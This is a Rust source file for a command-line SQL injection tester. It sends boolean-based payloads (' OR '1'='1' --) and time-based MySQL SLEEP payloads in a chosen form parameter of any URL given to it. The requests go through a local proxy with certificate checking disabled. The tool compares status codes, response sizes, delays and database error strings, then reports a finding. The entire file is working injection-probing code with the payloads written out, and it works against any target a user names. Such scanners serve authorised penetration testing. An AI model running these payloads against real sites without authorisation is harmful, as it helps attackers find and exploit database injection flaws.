use reqwest::{Client, Proxy, Response, StatusCode};
use std::time::{Duration, Instant};
use std::env;
use std::collections::HashMap;
use anyhow::{anyhow, Result};
use tokio;

async fn send_request(
    client: &Client, 
    url: &str, 
    form_map: &HashMap<String, String>
) -> (Result<Response, reqwest::Error>, Duration) {
    let start = Instant::now();
    let resp = client.post(url).form(form_map).send().await;
    let elapsed = start.elapsed();
    (resp, elapsed)
}

fn check_sql_errors(text: &str) -> bool {
    let error_patterns = [
        "sql syntax", "mysql", "postgresql", "ora-", "syntax error",
        "sql error", "database error", "mssql", "sqlite", "unterminated",
        "unexpected end", "quoted string",
    ];
    
    let text_lower = text.to_lowercase();
    error_patterns.iter().any(|&pattern| text_lower.contains(pattern))
}

#[tokio::main]
async fn main() -> Result<()> {
    
    let mut args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        eprintln!("Usage: {} <url> <param_to_test> [other_field=val ...]", args[0]);
        std::process::exit(2); 
    }    
    let url = args[1].clone();
    let target_param = args[2].clone();

    let mut form: HashMap<String, String> = HashMap::new();
    for kv in args.drain(3..) {
        if let Some(eq) = kv.find('=') {
            let k = kv[..eq].to_string();
            let v = kv[eq+1..].to_string();
            form.insert(k, v);
        }
    }

    let proxy_url = "http://127.0.0.1:8080";

    let client = Client::builder()
        .timeout(Duration::from_secs(15))
        .proxy(Proxy::all(proxy_url)?) 
        .danger_accept_invalid_certs(true)
        .build()?;

    println!("\n[*] SQL Injection Tester");
    println!("[*] Target: {}", url);
    println!("[*] Parameter: {}", target_param);
    println!("[*] Proxy: {}\n", proxy_url);
    
    let benign = "normalvalue";
    let payload_true = "' OR '1'='1' -- ";
    let payload_false = "' OR '1'='2' -- ";
    let time_payload = "' OR IF(1, SLEEP(5), 0) -- ";
    let time_payload_control = "' OR IF(1, SLEEP(0), 0) -- ";

    let mut baseline_form = form.clone();
    baseline_form.insert(target_param.clone(), benign.to_string());
    println!("[1] Baseline request");
    
    let (baseline_resp_res, baseline_time) = send_request(&client, &url, &baseline_form).await;
    let (baseline_status, baseline_text) = match baseline_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string()); 
            (s, t)
        }
        Err(e) => {
            return Err(anyhow!("Baseline request failed: {}", e)); 
        }
    };
    
    println!("    Status: {} | Time: {:.3}s | Size: {} bytes", 
             baseline_status, baseline_time.as_secs_f64(), baseline_text.len());
    
    if baseline_status.is_server_error() {
        println!("    [!] Baseline already returning 5xx error");
    }
    
    if check_sql_errors(&baseline_text) {
        println!("    [!] SQL error detected in baseline response");
    }

    let mut true_form = form.clone();
    true_form.insert(target_param.clone(), payload_true.to_string());
    println!("\n[2] Boolean TRUE payload: {}", payload_true.trim());
    
    let (true_resp_res, true_time) = send_request(&client, &url, &true_form).await;
    let (true_status, true_text) = match true_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string());
            (s, t)
        }
        Err(e) => {
            println!("    [!] Request failed: {}", e);
            (StatusCode::INTERNAL_SERVER_ERROR, "<error>".to_string()) 
        }
    };
    
    println!("    Status: {} | Time: {:.3}s | Size: {} bytes", 
             true_status, true_time.as_secs_f64(), true_text.len());
    
    let true_has_sql_error = check_sql_errors(&true_text);
    if true_has_sql_error {
        println!("    [!] SQL error detected in response");
    }

    let mut false_form = form.clone();
    false_form.insert(target_param.clone(), payload_false.to_string());
    println!("\n[3] Boolean FALSE payload: {}", payload_false.trim());
    
    let (false_resp_res, false_time) = send_request(&client, &url, &false_form).await;
    let (false_status, false_text) = match false_resp_res {
        Ok(r) => {
            let s = r.status();
            let t = r.text().await.unwrap_or_else(|_| "<failed to read body>".to_string());
            (s, t)
        }
        Err(e) => {
            println!("    [!] Request failed: {}", e);
            (StatusCode::INTERNAL_SERVER_ERROR, "<error>".to_string())
        }
    };
    
    println!("    Status: {} | Time: {:.3}s | Size: {} bytes", 
             false_status, false_time.as_secs_f64(), false_text.len());
    
    let false_has_sql_error = check_sql_errors(&false_text);
    if false_has_sql_error {
        println!("    [!] SQL error detected in response");
    }

    println!("\n[*] Analyzing results...");
    
    let mut boolean_vuln = false;
    let mut indicators = Vec::new();

    if true_status != baseline_status {
        let msg = format!("Status changed with TRUE payload: {} -> {}", baseline_status, true_status);
        println!("    [+] {}", msg);
        indicators.push(msg);
        
        if true_status.is_server_error() && !baseline_status.is_server_error() {
            println!("    [+] TRUE payload triggered 5xx error (likely SQL error)");
            boolean_vuln = true;
        }
    }
    
    if true_status != false_status {
        let msg = format!("Different status codes: TRUE={} FALSE={}", true_status, false_status);
        println!("    [+] {}", msg);
        indicators.push(msg);
        boolean_vuln = true;
    }

    if true_has_sql_error && !check_sql_errors(&baseline_text) {
        println!("    [+] SQL error message appeared with TRUE payload");
        boolean_vuln = true;
    }
    
    if false_has_sql_error && !check_sql_errors(&baseline_text) {
        println!("    [+] SQL error message appeared with FALSE payload");
        boolean_vuln = true;
    }

    let len_baseline = baseline_text.len() as isize;
    let len_true = true_text.len() as isize;
    let len_false = false_text.len() as isize;
    let diff_true_false = (len_true - len_false).abs();
    let threshold = len_baseline.abs() / 10 + 50;

    if diff_true_false > threshold {
        println!("    [+] Significant size difference between TRUE and FALSE: {} bytes (threshold: {})", 
                 diff_true_false, threshold);
        boolean_vuln = true;
    }

    if boolean_vuln {
        println!("\n[!!!] VULNERABILITY FOUND: SQL Injection (Boolean-based)");
        println!("      Parameter: '{}'", target_param);
        if !indicators.is_empty() {
            println!("      Indicators:");
            for ind in indicators {
                println!("        - {}", ind);
            }
        }
    } else {
        println!("\n[*] No boolean-based SQL injection detected");
    }

    println!("\n[4] Time-based test (SLEEP)");
    
    let mut ctrl_form = form.clone();
    ctrl_form.insert(target_param.clone(), time_payload_control.to_string());
    println!("    Control payload (SLEEP(0))");
    
    let (ctrl_resp_res, ctrl_elapsed) = send_request(&client, &url, &ctrl_form).await;
    let ctrl_result = match ctrl_resp_res {
        Ok(r) => {
            println!("    Status: {} | Time: {:.3}s", r.status(), ctrl_elapsed.as_secs_f64());
            true
        },
        Err(e) => {
            println!("    [!] Request failed: {}", e);
            false
        }
    };

    let mut time_form = form.clone();
    time_form.insert(target_param.clone(), time_payload.to_string());
    println!("\n    Time payload (SLEEP(5)) - waiting for delay...");
    
    let (time_resp_res, time_elapsed) = send_request(&client, &url, &time_form).await;
    let time_result = match time_resp_res {
        Ok(r) => {
            println!("    Status: {} | Time: {:.3}s", r.status(), time_elapsed.as_secs_f64());
            true
        },
        Err(e) => {
            println!("    [!] Request failed: {}", e);
            false
        }
    };

    if time_result && ctrl_result {
        let time_diff = time_elapsed.as_secs_f64() - ctrl_elapsed.as_secs_f64();
        
        println!("\n    Control time: {:.3}s", ctrl_elapsed.as_secs_f64());
        println!("    SLEEP(5) time: {:.3}s", time_elapsed.as_secs_f64());
        println!("    Difference: {:.3}s", time_diff);

        if time_diff > 4.0 {
            println!("\n[!!!] VULNERABILITY FOUND: SQL Injection (Time-based)");
            println!("      Parameter: '{}'", target_param);
            println!("      Delay observed: {:.3}s", time_diff);
        } else if time_diff > 2.0 {
            println!("\n[*] Suspicious delay of {:.3}s (possible vulnerability)", time_diff);
        } else {
            println!("\n[*] No significant delay detected");
        }
    } else {
        println!("\n[*] Time-based test incomplete (request failed)");
    }

    println!();
    Ok(())
}